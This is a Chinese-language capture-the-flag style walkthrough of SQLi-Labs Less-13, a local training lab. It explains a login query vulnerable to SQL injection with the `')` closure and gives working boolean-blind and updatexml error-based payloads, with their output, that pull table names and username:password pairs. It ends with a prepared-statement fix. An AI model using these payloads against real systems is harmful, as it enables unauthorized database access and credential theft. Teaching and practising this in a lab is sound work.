# SQLi-Labs Less-13 POST 括号单引号盲注 通关笔记

> L13 = POST + `')` 闭合 + **没有回显位**。
>
> 但它有个很有意思的信号：**成功时显示一张 flag 图片。**

---

## 一、这题在干什么

| 项目 | 内容 |
| --- | --- |
| 靶场 | SQLi-Labs |
| 关卡 | Less-13 (POST - Double Injection - Single quote - String with twist) |
| 地址 | `http://localhost/sqli-labs/Less-13/` |
| 传参 | POST（`uname` / `passwd`） |
| 类型 | 字符型 + 单引号 + 括号 |
| 回显位 | ❌ **没有** |
| 报错输出 | ✅ **有** |

---

## 二、后台代码

```php
$sql="SELECT username, password FROM users
      WHERE username=('$uname') and password=('$passwd') LIMIT 0,1";
```

**闭合符 = `')`**

### 2.1 输出逻辑（关键）

```php
if($row){
    //echo 'Your Login name:'. $row['username'];   ← 被注释了
    //echo 'Your Password:' .$row['password'];     ← 被注释了
    echo '<img src="../images/flag.jpg" />';        ← 只显示一张图
}else{
    print_r(mysqli_error($con1));                   ← 或者打印报错
}
```

**所以这关有两个信号：**

| 信号 | 来源 |
| --- | --- |
| **成功时出现 `flag.jpg` 图片** | 有数据 |
| **失败时打印 SQL 报错** | `mysqli_error()` |

---

## 三、我的解题步骤

### 步骤 1：确认成功信号

```
uname=1') or 1=1 -- 
passwd=x
```

实测：**页面出现了 flag 图片**（HTML 里有 `flag.jpg`）。

### 步骤 2：确认为假时没图

```
uname=1') and 1=2 -- 
passwd=x
```

实测：**没有 flag 图片。**

**这就是布尔信号。**

### 步骤 3：报错注入爆库名

```
uname=1') and updatexml(1,concat(0x7e,database()),1) -- 
passwd=x
```

实测返回：

```
XPATH syntax error: '~security~'
```

### 步骤 4：爆表名

```
uname=1') and updatexml(1,concat(0x7e,
(select group_concat(table_name) from information_schema.tables
where table_schema=database()),0x7e),1) -- 
```

实测：

```
~emails,referers,uagents,users~
```

### 步骤 5：爆字段

```
uname=1') and updatexml(1,concat(0x7e,
(select group_concat(column_name) from information_schema.columns
where table_name='users' and table_schema=database()),0x7e),1) -- 
```

实测：

```
~id,username,password~
```

### 步骤 6：爆数据

```
uname=1') and updatexml(1,concat(0x7e,
(select concat(username,0x3a,password) from users limit 0,1),0x7e),1) -- 
```

实测：

```
~Dumb:Dumb~
```

**改 `limit 0,1` → `1,1` → `2,1`，一条条取。**

---

## 四、原理分析

### 4.1 为什么只能盲注或报错

**因为 `echo $row['username']` 被注释掉了。**

```php
//echo 'Your Login name:'. $row['username'];
```

**没有"展示口"，union 拿到的数据也没人打印。**

### 4.2 两个可用信号

| 信号 | 粒度 | 方法 |
| --- | --- | --- |
| flag 图片有无 | 1 比特 | 布尔盲注 |
| `mysqli_error()` 内容 | 32 字符 | **报错注入** |

**报错注入快得多，优先用它。**

### 4.3 布尔盲注怎么写

```
uname=1') and (条件) -- 
```

**条件为真 → flag 图出现；为假 → 没有图。**

例如：

```
uname=1') and length(database())=8 -- 
uname=1') and ascii(substr(database(),1,1))=115 -- 
```

---

## 五、和 L12 的区别

| | L12 | **L13** |
| --- | --- | --- |
| 闭合 | `")` | **`')`** |
| 回显位 | ✅ 有 | ❌ **没有** |
| 报错 | 有 | 有 |
| 方法 | union | **报错注入 / 盲注** |

**一模一样的表，换了引号 + 关掉了回显。**

---

## 六、踩坑

### 坑 1：以为页面空白就是没成功

**L13 的"成功"不是文字，是一张图片。**

**按 F12 看 HTML，搜 `flag.jpg` 才知道。**

### 坑 2：用 union 拿不到数据

```
uname=-1') union select 1,2 -- 
```

**页面不会有 `1`、`2`——因为没有 echo。**

**必须换报错注入或盲注。**

### 坑 3：`-- ` 的空格

**自己拼 body 时用 `-- `，不要 `--+`（会被编码成 `%2B`）。**

---

## 七、防御

```php
$stmt = $mysqli->prepare(
  "SELECT username, password FROM users WHERE username=? AND password=? LIMIT 0,1");
$stmt->bind_param('ss', $uname, $passwd);
$stmt->execute();
```

**外加：登录失败不要打印 `mysqli_error()`——它就是报错注入的入口。**

---

## 八、总结

| 要点 | 内容 |
| --- | --- |
| 闭合 | `')` |
| 回显位 | ❌ 没有 |
| 成功信号 | **flag.jpg 图片** |
| 方法 | 报错注入（首选）/ 布尔盲注 |
| 库名 | `security` |

**一句话**：

> **L13 把"展示口"关掉了，但留了两个新口子：一张图片和一条报错。**

---

## 参考

- [sqli-labs GitHub](https://github.com/Audi-1/sqli-labs)
- [OWASP: Blind SQL Injection](https://owasp.org/www-community/attacks/Blind_SQL_Injection)
